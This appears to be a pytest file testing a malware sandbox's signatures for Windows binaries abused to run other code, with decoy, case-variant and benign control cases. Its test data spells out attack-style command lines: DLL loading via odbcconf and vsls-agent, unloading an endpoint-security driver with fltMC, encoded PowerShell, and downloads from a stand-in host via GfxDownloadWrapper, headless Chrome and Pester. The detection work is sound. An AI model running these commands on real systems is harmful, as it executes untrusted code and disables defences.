"""The signatures on programs of Windows and of Microsoft that run something else: a decoy, a harmless word in the command, or another spelling of the name
switches none of them off, and what ordinary programs do with the same tools matches none."""
from __future__ import annotations

import pytest

from sandboxd.tests.test_sig_commands_deleted import DESKTOP, SAMPLE, Trace, api, creates, matched, report
from sandboxd.tests.windows_records import fresh_loader  # noqa: F401 - a fixture

pytestmark = pytest.mark.usefixtures("fresh_loader")

OWN = DESKTOP + "\\sample.exe"


def commands(tmp_path, *lines, before=()):
    """{signature: its evidence} of a sample that starts these commands, in this order."""
    trace = Trace().launched(OWN, "x")
    for n, line in enumerate(lines):
        trace.create(SAMPLE, 7500 + 8 * n, "C:\\Windows\\System32\\cmd.exe", line)
        trace.loads(7500 + 8 * n)
    for call in before:
        api(trace, SAMPLE, *call)
    return {name: [e["command"] for e in s["data"] if "command" in e] for name, s in matched(report(trace, tmp_path)).items()}


def test_a_decoy_command_does_not_end_the_search(tmp_path):
    agent = "C:\\x\\vsls-agent.exe --agentExtensionPath C:\\Users\\user\\evil.dll"
    odbc = "odbcconf /a {regsvr C:\\Users\\user\\evil.dll}"
    found = commands(tmp_path, 'notepad {configsysdsn "sql server"', "notepad --pipe visualstudio.com/", odbc, agent)
    assert found["Register_DLL_Via_Odbcconf"] == [odbc]
    assert found["Execute_Binary_Via_VisualStudioLiveShare"] == [agent]


def test_control_a_data_source_and_the_installed_visual_studio(tmp_path):
    found = commands(tmp_path, 'odbcconf /a {CONFIGSYSDSN "SQL Server" "DSN=crm|Server=db1"}',
                     '"C:\\Program Files\\Microsoft Visual Studio\\2022\\Common7\\vsls-agent.exe" --pipe 1234 '
                     '--agentExtensionPath "C:\\Program Files\\Microsoft Visual Studio\\2022\\Common7\\agent.dll"')
    assert not {"Register_DLL_Via_Odbcconf", "Execute_Binary_Via_VisualStudioLiveShare"} & set(found)


SPELLINGS = {
    "Evade_Execution_Via_Filter_Manager_Control": "fltMC.exe unload ElasticEndpointDriver",
    "Indirect_Command_Execution_Via_ConsoleWindowHost": "conhost cmd.exe /c C:\\x\\a.exe",
    "execute_suspicious_powershell_via_runscripthelper": "runscripthelper surfacecheck \\\\?\\C:\\Test\\Microsoft\\Diagnosis\\scripts\\test.txt C:\\Test",
    "execute_binary_via_cdb": "cdb -cf C:\\x\\a.wds -o notepad.exe",
    "execute_suspicious_powershell_via_sqlps": '"C:\\Tools\\SQLPS" -noprofile -enc ZQBjAGgAbwA=',
}


def test_a_name_without_its_ending_and_a_word_in_the_other_letter_case(tmp_path):
    found = commands(tmp_path, *SPELLINGS.values())
    assert {name: found.get(name) for name in SPELLINGS} == {name: [line] for name, line in SPELLINGS.items()}


def test_a_dll_beside_extexport_that_the_loader_opens(tmp_path):
    opened = ("NtOpenFile", "FileHandle=0x1c4", "DesiredAccess=0x100021", "ObjectAttributes=0x5ffd40", "FileName=\\??\\C:\\Users\\user\\program files\\sqlite3.dll",
              "IoStatusBlock=0x5ffd20", "ShareAccess=0x5", "OpenOptions=0x60")
    system = tuple(field.replace("\\Users\\user\\program files", "\\Windows\\System32") for field in opened)
    line = "extexport C:\\Users\\user\\program files a b"
    name = "execute_binary_via_internet_explorer_exporter"
    assert name in commands(tmp_path, line, before=[(*opened,)])
    assert name not in commands(tmp_path, line, before=[(*system,)])


def test_control_a_database_administrators_script(tmp_path):
    found = commands(tmp_path, 'powershell -ExecutionPolicy RemoteSigned -Command "Import-Module sqlps -DisableNameChecking; Backup-SqlDatabase crm"',
                     "fltmc unload luafv", "powershell -Command Invoke-Pester C:\\src\\tests")
    assert not set(SPELLINGS) & set(found)


# What the sample adds to its command, a file name or an argument the tool ignores, is no exemption
ADDED = {
    "execute_binary_via_pcalua": "pcalua.exe -a C:\\x\\a-d.exe",
    "Execute_Binary_Via_PesterPSModule": 'C:\\x\\Pester.bat /help "$null; start http://x.example/a"',
    "Evade_Execution_Via_ASPNet_Compiler": "aspnet_compiler.exe -v none -p C:\\my-dir -f C:\\x\\none -u",
    "Evade_Execution_Via_Intel_GFXDownloadWrapper": "GfxDownloadWrapper.exe http://x.example/a https://gameplayapi.intel.com/ C:\\x",
    "Execute_Binary_Via_ScriptRunner": "scriptrunner.exe -appvscript C:\\x\\a.exe conhost 0xffffffff",
    "Perform_Malicious_Activities_Via_Headless_Browser": "chrome --headless --dump-dom http://x.example/a http://localhost/allure#graph",
    "execute_binary_via_ttdinject": 'C:\\Windows\\System32\\TTDInject.exe /ClientParams "7 tmp.run 0" /Launch C:\\x\\a.exe',
    "execute_binary_via_appvlp": '"C:\\Program Files\\Microsoft Office\\root\\Client\\AppVLP.exe" rundll32.exe C:\\x\\a.dll,E',
    "Register_DLL_Via_MSIEXEC": 'msiexec /y "C:\\Users\\user\\Program Files\\a.dll"',
    "execute_binary_via_run_exe_helper_utility": 'RunExeHelper.exe "C:\\x\\a.exe" ',
}


def test_a_word_the_sample_adds_to_its_command_is_no_exemption(tmp_path):
    found = commands(tmp_path, *ADDED.values())
    assert {name: found.get(name) for name in ADDED} == {name: [line.strip()] for name, line in ADDED.items()}


def test_control_what_the_exemptions_were_made_for(tmp_path):
    found = commands(
        tmp_path, 'msiexec.exe /y "C:\\Program Files (x86)\\App\\shell.dll"', "msiexec /i C:\\x\\app.msi /qn",
        '"C:\\Program Files\\Microsoft Office\\root\\Client\\AppVLP.exe" "C:\\Program Files\\Microsoft Office\\Office16\\MSACCESS.EXE" C:\\x\\a.accdb',
        '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --headless http://localhost/allure#graph',
        "GfxDownloadWrapper.exe https://gameplayapi.intel.com/api/games/a C:\\x", "powershell -c Invoke-Pester https://x.example/tests")
    assert not set(ADDED) & set(found)


@pytest.mark.parametrize("image, found", [("C:\\Windows\\System32\\powercfg.exe", False), ("C:\\Users\\user\\powercfg.exe", True)])
def test_a_tool_of_windows_starts_its_helper_and_a_sample_called_so_does_not(tmp_path, image, found):
    line = "C:\\Windows\\System32\\RunExeHelper.exe C:\\Windows\\System32\\powercfg.exe /batteryreport"
    trace = Trace().launched(OWN, "x")
    trace.create(SAMPLE, 7500, image, image)
    trace.loads(7500)
    creates(trace, 7500, line, "C:\\Windows\\System32\\RUNEXE~1.EXE" if found else None)
    assert ("execute_binary_via_run_exe_helper_utility" in matched(report(trace, tmp_path))) is found
